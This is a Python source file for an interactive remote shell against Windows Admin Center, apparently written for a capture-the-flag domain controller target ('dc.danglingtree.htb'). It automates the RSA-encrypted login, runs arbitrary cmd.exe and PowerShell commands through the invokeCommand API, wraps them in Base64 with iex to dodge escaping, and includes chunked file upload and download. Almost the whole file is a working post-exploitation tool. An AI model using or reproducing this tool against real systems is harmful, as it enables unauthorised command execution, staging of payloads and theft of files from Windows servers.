#!/usr/bin/env python3
"""
WAC - Windows Admin Center Interactive Shell & Command Execution Tool
Combines API client + interactive TTY shell.

Based on the working wac_api_client2.py patterns:
- RSA-OAEP Form Authentication with HTML-extracted CSRF
- XSRF Anti-Forgery token handling
- PowerShell invokeCommand REST API
- Async polling for command results
- Re-authentication per command (WAC requires fresh auth per request)
- Interactive REPL shell with directory tracking

Usage:
  Single command:
    python3 wac.py -t http://dc.danglingtree.htb:6600 -n DC -u user -p pass -c "whoami"

  Interactive shell:
    python3 wac.py -t http://dc.danglingtree.htb:6600 -n DC -u user -p pass
"""

import json
import base64
import re
import sys
import os
import shlex
import time
import argparse
import urllib.parse
import urllib3
import requests
import ntpath
import atexit
from typing import Dict, Optional, Tuple

try:
    import readline
    HAS_READLINE = True
except ImportError:
    HAS_READLINE = False

from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa as rsa_mod

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


# ────────────────────────────────────────────
#    WAC REST API Client
# ────────────────────────────────────────────

class WACClient:
    """Client for Microsoft Windows Admin Center REST endpoints."""

    def __init__(self, target_url: str, verify_ssl: bool = False):
        target_url = target_url.rstrip("/")
        parsed = urllib.parse.urlparse(target_url)
        if not parsed.scheme or not parsed.hostname:
            raise ValueError(f"Invalid WAC URL: {target_url}")
        self.protocol = parsed.scheme.lower()
        self.port = parsed.port or (443 if self.protocol == "https" else 80)
        self.target_host = parsed.hostname
        self.base_url = f"{self.protocol}://{self.target_host}:{self.port}"
        self.verify_ssl = verify_ssl
        self.session = requests.Session()
        self.session.verify = verify_ssl

        self.xsrf_token: Optional[str] = None
        self.wac_session: Optional[str] = None

        # Polling config
        self.poll_interval: float = 2.0
        self.poll_timeout: int = 120

    @staticmethod
    def _b64url_decode(s: str) -> bytes:
        return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

    def login_rsa(self, username: str, password: str) -> bool:
        """
        Authenticates to WAC using RSA-OAEP encrypted form authentication.
        Extracts CSRF from HTML page (proven working pattern).
        """
        # Step 1: GET / to extract HTML CSRF token
        try:
            resp_root = self.session.get(f"{self.base_url}/", timeout=15)
            match = re.search(r'name="csrf"[^>]*value="([^"]+)"', resp_root.text)
            if not match:
                return False
            csrf_token = match.group(1)
        except Exception as e:
            print(f"[-] Error fetching login page: {e}")
            return False

        # Step 2: POST /api/user/key to fetch JWK public key
        try:
            resp_key = self.session.post(
                f"{self.base_url}/api/user/key",
                json={"csrf": csrf_token},
                timeout=15
            )
            if resp_key.status_code != 200:
                print(f"[-] Failed to fetch JWK (HTTP {resp_key.status_code}): {resp_key.text[:200]}")
                return False

            jwk = resp_key.json()["jwk"]
            n = int.from_bytes(self._b64url_decode(jwk["n"]), "big")
            e = int.from_bytes(self._b64url_decode(jwk["e"]), "big")
            pub_key = rsa_mod.RSAPublicNumbers(e, n).public_key()
        except Exception as e:
            print(f"[-] Error retrieving/parsing RSA public key: {e}")
            return False

        # Step 3: RSA-OAEP Encrypt credentials
        data_json = json.dumps({"username": username, "password": password, "csrf": csrf_token})
        encrypted_bytes = pub_key.encrypt(
            data_json.encode("utf-8"),
            padding.OAEP(
                mgf=padding.MGF1(hashes.SHA256()),
                algorithm=hashes.SHA256(),
                label=None
            )
        )
        packet_b64 = base64.b64encode(encrypted_bytes).decode("utf-8")

        # Step 4: POST /api/user/login
        try:
            resp_login = self.session.post(
                f"{self.base_url}/api/user/login",
                json={"packet": packet_b64, "csrf": csrf_token},
                timeout=15
            )

            if resp_login.status_code != 200:
                print(f"[-] Login failed (HTTP {resp_login.status_code}): {resp_login.text[:200]}")
                return False

            xsrf = self.session.cookies.get("XSRF-TOKEN")
            wac_sess = self.session.cookies.get("WAC-SESSION")

            if not xsrf:
                print("[-] Login response missing XSRF-TOKEN cookie.")
                return False

            self.xsrf_token = xsrf
            self.wac_session = wac_sess
            self.session.headers["X-Xsrf-Token"] = xsrf
            return True
        except Exception as e:
            print(f"[-] Error during login: {e}")
            return False

    def invoke_powershell_command(self, node_name: str, script_code: str) -> Dict:
        """
        POST /api/services/WinREST/Powershell/nodes/{node_name}/invokeCommand
        With async polling for results.
        """
        endpoint = f"{self.base_url}/api/services/WinREST/Powershell/nodes/{node_name}/invokeCommand"

        payload = {
            "properties": {
                "script": script_code,
                "command": "x",
                "module": "",
                "state": "ready",
                "useInProcRunspace": False,
                "invokeMode": "Polling"
            }
        }

        try:
            headers = {"x-xsrf-token": self.xsrf_token} if self.xsrf_token else {}
            resp = self.session.post(endpoint, json=payload, headers=headers, timeout=30)

            try:
                result = resp.json()
            except json.JSONDecodeError:
                return {"status_code": resp.status_code, "raw_response": resp.text}

            # Poll for completion if not immediately done
            if not self._is_completed(result.get("completed")):
                result = self._poll_for_completion(endpoint, result)

            return result
        except Exception as e:
            return {"error": str(e)}

    def _poll_for_completion(self, base_endpoint: str, initial_response: Dict) -> Dict:
        """Polls GET .../invokeCommand/{sessionId} until completed=True."""
        result = initial_response
        job_id = result.get("sessionId") or result.get("id")
        if not job_id:
            return result

        poll_url = f"{base_endpoint}/{job_id}"
        deadline = time.time() + self.poll_timeout

        while time.time() < deadline:
            time.sleep(self.poll_interval)
            try:
                headers = {"x-xsrf-token": self.xsrf_token} if self.xsrf_token else {}
                poll_resp = self.session.get(poll_url, headers=headers, timeout=30)

                if poll_resp.status_code != 200:
                    return {"error": f"Poll HTTP {poll_resp.status_code}", "raw_response": poll_resp.text[:500]}

                result = poll_resp.json()
                if self._is_completed(result.get("completed")):
                    return result
            except Exception as e:
                return {"error": f"Poll failed: {e}"}

        return {"error": "Timed out waiting for completion", "partial": result}

    @staticmethod
    def _is_completed(value) -> bool:
        if isinstance(value, bool):
            return value
        if isinstance(value, str):
            return value.lower() == "true"
        return False

    @staticmethod
    def build_b64_powershell_payload(ps_script: str) -> str:
        """Encodes a PowerShell script to Base64 wrapper to avoid escaping issues."""
        b64_str = base64.b64encode(ps_script.encode("utf-8")).decode("utf-8")
        return (
            f"$b64='{b64_str}'; "
            f"$d=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($b64)); "
            f"iex $d"
        )


# ─────────────────────────────────────────────────────────────
#  Helper: parse WAC JSON response into clean text
# ─────────────────────────────────────────────────────────────

def parse_wac_output(response_json: dict) -> Tuple[str, str]:
    """
    Returns (stdout, stderr) from WAC response.
    Results can be strings or objects.
    """
    if not response_json:
        return "", ""

    if "error" in response_json:
        return "", response_json["error"]

    def serialize(x):
        if isinstance(x, str):
            return x
        if isinstance(x, dict) and "value" in x:
            return str(x["value"])
        return json.dumps(x, ensure_ascii=False) if not isinstance(x, str) else x

    stdout_lines = [serialize(x) for x in (response_json.get("results") or [])]
    stderr_lines = [serialize(x) for x in (response_json.get("errors") or [])]

    return "\n".join(stdout_lines).strip(), "\n".join(stderr_lines).strip()


# ─────────────────────────────────────────────────────────────
#  Interactive TTY Shell
# ─────────────────────────────────────────────────────────────

class WACShell:
    """Interactive command shell over WAC REST API. Re-authenticates per command."""

    def __init__(self, target_url: str, username: str, password: str, node_name: str):
        self.target_url = target_url
        self.target_host = urllib.parse.urlparse(target_url).hostname
        self.port = urllib.parse.urlparse(target_url).port
        self.username = username
        self.password = password
        self.node_name = node_name

        self.current_user: str = username
        self.current_path: str = "C:\\Windows\\System32"
        self.running: bool = True

        # ── readline: history + arrow-key line editing ──
        if HAS_READLINE:
            readline.parse_and_bind("tab: complete")
            self._histfile = os.path.expanduser("~/.wac_history")
            try:
                readline.read_history_file(self._histfile)
            except (FileNotFoundError, PermissionError):
                pass
            atexit.register(self._save_history)

    def _save_history(self):
        if HAS_READLINE and hasattr(self, "_histfile"):
            try:
                readline.write_history_file(self._histfile)
            except Exception:
                pass

    def _prompt(self) -> str:
        if HAS_READLINE:
            return (
                f"\001\033[1;31m\002{self.current_user}\001\033[0m\002 "
                f"\001\033[1;34m\002{self.current_path}\001\033[0m\002> "
            )
        return f"\033[1;31m{self.current_user}\033[0m \033[1;34m{self.current_path}\033[0m> "

    def _exec(self, cmd: str) -> Tuple[str, str]:
        """
        Full execution cycle: fresh login → build payload → execute → poll → parse.
        The command is Base64-encoded inside the PowerShell script so quotes,
        pipes, ampersands, etc. are never mangled by shell escaping.
        """
        client = WACClient(target_url=self.target_url)

        if not client.login_rsa(self.username, self.password):
            return "", "Authentication failed"

        # Transport the command safely via Base64 to avoid all quoting issues
        cmd_b64 = base64.b64encode(cmd.encode("utf-8")).decode("utf-8")
        ps_code = (
            f"$cmd_b64='{cmd_b64}'; "
            f"$cmd=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($cmd_b64)); "
            f"cmd.exe /c $cmd"
        )
        payload = client.build_b64_powershell_payload(ps_code)
        result = client.invoke_powershell_command(self.node_name, payload)

        return parse_wac_output(result)

    def _exec_ps(self, ps_script: str) -> Tuple[str, str]:
        """Execute raw PowerScript directly (no cmd.exe wrapper)."""
        client = WACClient(target_url=self.target_url)

        if not client.login_rsa(self.username, self.password):
            return "", "Authentication failed"

        payload = client.build_b64_powershell_payload(ps_script)
        result = client.invoke_powershell_command(self.node_name, payload)

        return parse_wac_output(result)

    def init_environment(self):
        """Fetches remote username and working directory for the prompt."""
        print("[*] Initializing remote session...")

        out, _ = self._exec("whoami")
        if out:
            self.current_user = out.strip()

        out, _ = self._exec("cd")
        if out:
            self.current_path = out.strip()

        print(f"[+] Connected as [{self.current_user}] at [{self.current_path}]\n")

    def handle_cd(self, new_dir: str):
        """Changes directory remotely and updates local prompt state."""
        test_cmd = f'cd /d "{self.current_path}" && cd /d "{new_dir}" && cd'
        out, err = self._exec(test_cmd)

        if out and "cannot find" not in out.lower():
            self.current_path = out.splitlines()[-1].strip()
        else:
            print(f"The system cannot find the path specified: {new_dir}")
            if err:
                print(err)

    def do_upload(self, local_path: str, remote_path: str, chunk_size: int = 10000):
        """Upload a local file to the remote node via chunked Base64."""
        if chunk_size <= 0:
            print("[!] chunk_size must be a positive integer")
            return

        # Resolve local path against CWD if relative
        if not os.path.isabs(local_path):
            local_path = os.path.join(os.getcwd(), local_path)
        local_path = os.path.normpath(local_path)

        # Resolve remote path against current remote directory if relative
        if not ntpath.isabs(remote_path):
            remote_path = ntpath.join(self.current_path, remote_path)
        remote_path = ntpath.normpath(remote_path)

        if not os.path.isfile(local_path):
            print(f"[!] Local file not found: {local_path}")
            return

        with open(local_path, "rb") as f:
            data = f.read()

        b64_data = base64.b64encode(data).decode("utf-8")
        total = len(b64_data)

        # Ensure remote directory exists
        remote_dir = ntpath.dirname(remote_path)
        if remote_dir:
            _, err = self._exec_ps(
                f'New-Item -ItemType Directory -Force -Path "{remote_dir}" | Out-Null'
            )
            if err:
                print(f"[!] mkdir warning: {err}")

        # Seed empty file
        self._exec_ps(f'Set-Content -Path "{remote_path}" -Value "" -NoNewline')

        print(f"[*] Uploading {os.path.basename(local_path)} -> {remote_path}")
        for i in range(0, total, chunk_size):
            chunk = b64_data[i:i+chunk_size]
            _, err = self._exec_ps(
                f'Add-Content -Path "{remote_path}" -Value "{chunk}" -NoNewline'
            )
            if err:
                print(f"\n[!] Upload failed at {((i)/total*100):.1f}%: {err}")
                return
            pct = min(100.0, ((i + len(chunk)) / total) * 100)
            print(f"\r    Progress: {pct:.1f}%", end="", flush=True)

        # Decode Base64 back to binary on the remote
        print("\r    Decoding on target...", end="", flush=True)
        _, err = self._exec_ps(
            f'$b64=Get-Content -Path "{remote_path}" -Raw; '
            f'$bytes=[System.Convert]::FromBase64String($b64); '
            f'[System.IO.File]::WriteAllBytes("{remote_path}", $bytes)'
        )
        if err:
            print(f"\n[!] Final decode error: {err}")
            return

        print(f"\r[+] Upload complete: {remote_path} ({len(data)} bytes)")

    def do_download(self, remote_path: str, local_path: str, chunk_size: Optional[int] = None):
        """Download a remote file via Base64 and save locally."""
        # Resolve remote path against current remote directory if relative
        if not ntpath.isabs(remote_path):
            remote_path = ntpath.join(self.current_path, remote_path)
        remote_path = ntpath.normpath(remote_path)

        # Resolve local path against CWD if relative
        if not os.path.isabs(local_path):
            local_path = os.path.join(os.getcwd(), local_path)
        local_path = os.path.normpath(local_path)

        if chunk_size is None:
            # Single-shot download
            print(f"[*] Downloading {remote_path}...", end="", flush=True)
            out, err = self._exec_ps(
                f'if (-not (Test-Path -Path "{remote_path}")) {{ Write-Output "WAC_ERROR_FILE_NOT_FOUND"; exit 1 }}; '
                f'$bytes=[System.IO.File]::ReadAllBytes("{remote_path}"); '
                f'[System.Convert]::ToBase64String($bytes)'
            )
            if err:
                print(f"\r[!] Download failed: {err}")
                return
            if "WAC_ERROR_FILE_NOT_FOUND" in out:
                print(f"\r[!] Remote file not found: {remote_path}")
                return
            if not out.strip():
                print(f"\r[!] Empty response")
                return

            try:
                raw = base64.b64decode(out.strip())
                local_dir = os.path.dirname(local_path)
                if local_dir:
                    os.makedirs(local_dir, exist_ok=True)
                with open(local_path, "wb") as f:
                    f.write(raw)
                print(f"\r[+] Downloaded {remote_path} -> {local_path} ({len(raw)} bytes)")
            except Exception as e:
                print(f"\r[!] Save error: {e}")
            return

        # Chunked download
        if chunk_size <= 0:
            print("[!] chunk_size must be a positive integer")
            return

        # Get remote file size
        out, err = self._exec_ps(
            f'if (-not (Test-Path -Path "{remote_path}")) {{ "WAC_ERROR_FILE_NOT_FOUND" }} else {{ (Get-Item "{remote_path}").Length }}'
        )
        if err:
            print(f"[!] Failed to stat remote file: {err}")
            return
        if "WAC_ERROR_FILE_NOT_FOUND" in out:
            print(f"[!] Remote file not found: {remote_path}")
            return
        try:
            total_size = int(out.strip())
        except ValueError:
            print(f"[!] Could not determine file size: {out}")
            return

        print(f"[*] Downloading {remote_path} ({total_size} bytes) in {chunk_size}-byte chunks...")
        local_dir = os.path.dirname(local_path)
        if local_dir:
            os.makedirs(local_dir, exist_ok=True)

        with open(local_path, "wb") as f:
            offset = 0
            while offset < total_size:
                ps = (
                    f'$fs=[System.IO.File]::OpenRead("{remote_path}"); '
                    f'$fs.Position={offset}; '
                    f'$buf=New-Object byte[] {chunk_size}; '
                    f'$read=$fs.Read($buf,0,{chunk_size}); '
                    f'$fs.Close(); '
                    f'if($read-gt0){{[System.Convert]::ToBase64String($buf,0,$read)}}'
                )
                out, err = self._exec_ps(ps)
                if err:
                    print(f"\n[!] Download failed at offset {offset}: {err}")
                    return
                if not out.strip():
                    print(f"\n[!] Empty chunk at offset {offset}")
                    return
                try:
                    raw = base64.b64decode(out.strip())
                except Exception as e:
                    print(f"\n[!] Decode error at offset {offset}: {e}")
                    return
                f.write(raw)
                offset += len(raw)
                pct = min(100.0, (offset / total_size) * 100)
                print(f"\r    Progress: {pct:.1f}%", end="", flush=True)

        print(f"\r[+] Downloaded {remote_path} -> {local_path} ({offset} bytes)")

    def run(self):
        """Main REPL loop."""
        target_str = self.target_url.rstrip("/")
        banner = f"""
        ======================================================================
                              WAC Interactive Shell 
            Target : {target_str:<48s}
            Node   : {self.node_name:<48s}
            Re-auth: Every command (fresh session per request)
        ======================================================================
        """
        print(banner)

        self.init_environment()

        while self.running:
            try:
                cmd_input = input(self._prompt()).strip()

                if not cmd_input:
                    continue

                # Built-in commands
                if cmd_input.lower() in ("exit", "quit"):
                    print("[*] Exiting shell.")
                    break

                if cmd_input.lower() == "help":
                    print("  exit/quit                          - Close shell")
                    print("  cd <path>                          - Change directory")
                    print("  upload <local> [remote] [chunk]    - Upload file to target")
                    print("  download <remote> [local] [chunk]  - Download file from target")
                    print("  Any other input is executed as cmd.exe /c <input>")
                    continue

                # Handle upload
                if cmd_input.lower().startswith("upload "):
                    try:
                        parts = shlex.split(cmd_input, posix=False)
                    except ValueError as e:
                        print(f"[!] Parse error: {e}")
                        continue
                    if len(parts) < 2:
                        print("Usage: upload <local_path> [remote_path] [chunk_size]")
                    else:
                        local_path = parts[1]
                        remote_path = (
                            parts[2]
                            if len(parts) > 2
                            else ntpath.join(self.current_path, os.path.basename(local_path))
                        )
                        try:
                            chunk_size = int(parts[3]) if len(parts) > 3 else 10000
                        except ValueError:
                            print("[!] chunk_size must be an integer")
                            continue
                        self.do_upload(local_path, remote_path, chunk_size)
                    continue

                # Handle download
                if cmd_input.lower().startswith("download "):
                    try:
                        parts = shlex.split(cmd_input, posix=False)
                    except ValueError as e:
                        print(f"[!] Parse error: {e}")
                        continue
                    if len(parts) < 2:
                        print("Usage: download <remote_path> [local_path] [chunk_size]")
                    else:
                        remote_path = parts[1]
                        local_path = (
                            parts[2]
                            if len(parts) > 2
                            else ntpath.basename(remote_path)
                        )
                        try:
                            chunk_size = int(parts[3]) if len(parts) > 3 else None
                        except ValueError:
                            print("[!] chunk_size must be an integer")
                            continue
                        self.do_download(remote_path, local_path, chunk_size)
                    continue

                # Handle cd
                if cmd_input.lower().startswith("cd ") or cmd_input.lower() in ("cd..", "cd\\"):
                    parts = cmd_input.split(maxsplit=1)
                    target_dir = parts[1] if len(parts) > 1 else ".."
                    if cmd_input.lower() == "cd\\":
                        target_dir = "\\"
                    self.handle_cd(target_dir)
                    continue

                # Regular command — cd + command both go inside cmd.exe /c
                full_cmd = f'cd /d "{self.current_path}" && {cmd_input}'
                out, err = self._exec(full_cmd)

                if out:
                    print(out)
                if err:
                    print(f"\033[1;33m{err}\033[0m")

            except (KeyboardInterrupt, EOFError):
                print("\n[*] Exiting shell.")
                break


# ─────────────────────────────────────────────────────────────
#  Main Entry Point
# ─────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="WAC Shell — Windows Admin Center Interactive Shell & Command Execution",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  Interactive shell:
    python3 wac.py -t http://dc.danglingtree.htb:6600 -n DC -u user -p pass

  Single command:
    python3 wac.py -t http://dc.danglingtree.htb:6600 -n DC -u user -p pass -c "whoami"
    python3 wac.py -t https://dc.danglingtree.htb:6600 -n DC -u user -p pass -c "ipconfig /all"
        """
    )
    parser.add_argument("-t", "--target", required=True, help="Target WAC URL (e.g. http://dc.danglingtree.htb:6600)")
    parser.add_argument("-n", "--node", required=True, help="Target Node name (e.g. DC)")
    parser.add_argument("-u", "--username", required=True, help="Domain username")
    parser.add_argument("-p", "--password", required=True, help="Domain password")
    parser.add_argument("-d", "--domain", default="", help="Domain name (optional)")
    parser.add_argument("-c", "--cmd", default=None, help="Single command to execute (non-interactive)")

    args = parser.parse_args()

    # ── Single command mode ──
    if args.cmd:
        client = WACClient(target_url=args.target)

        print(f"[*] Authenticating to {client.base_url} as {args.username}...")
        if not client.login_rsa(args.username, args.password):
            print("[-] Authentication failed.")
            sys.exit(1)
        print("[+] Login successful! Session tokens acquired.")

        # Same Base64-safe transport for single-command mode
        cmd_b64 = base64.b64encode(args.cmd.encode("utf-8")).decode("utf-8")
        ps_code = (
            f"$cmd_b64='{cmd_b64}'; "
            f"$cmd=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($cmd_b64)); "
            f"cmd.exe /c $cmd"
        )
        payload = client.build_b64_powershell_payload(ps_code)

        result = client.invoke_powershell_command(args.node, payload)

        out, err = parse_wac_output(result)
        if out:
            print(f"\n[+] Output:\n{out}")
        if err:
            print(f"\n[!] Errors:\n{err}")
        if not out and not err:
            print("\n[+] Response:")
            print(json.dumps(result, indent=2))

        sys.exit(0)

    # ── Interactive shell mode ──
    shell = WACShell(
        target_url=args.target,
        username=args.username,
        password=args.password,
        node_name=args.node
    )
    shell.run()


if __name__ == "__main__":
    main()
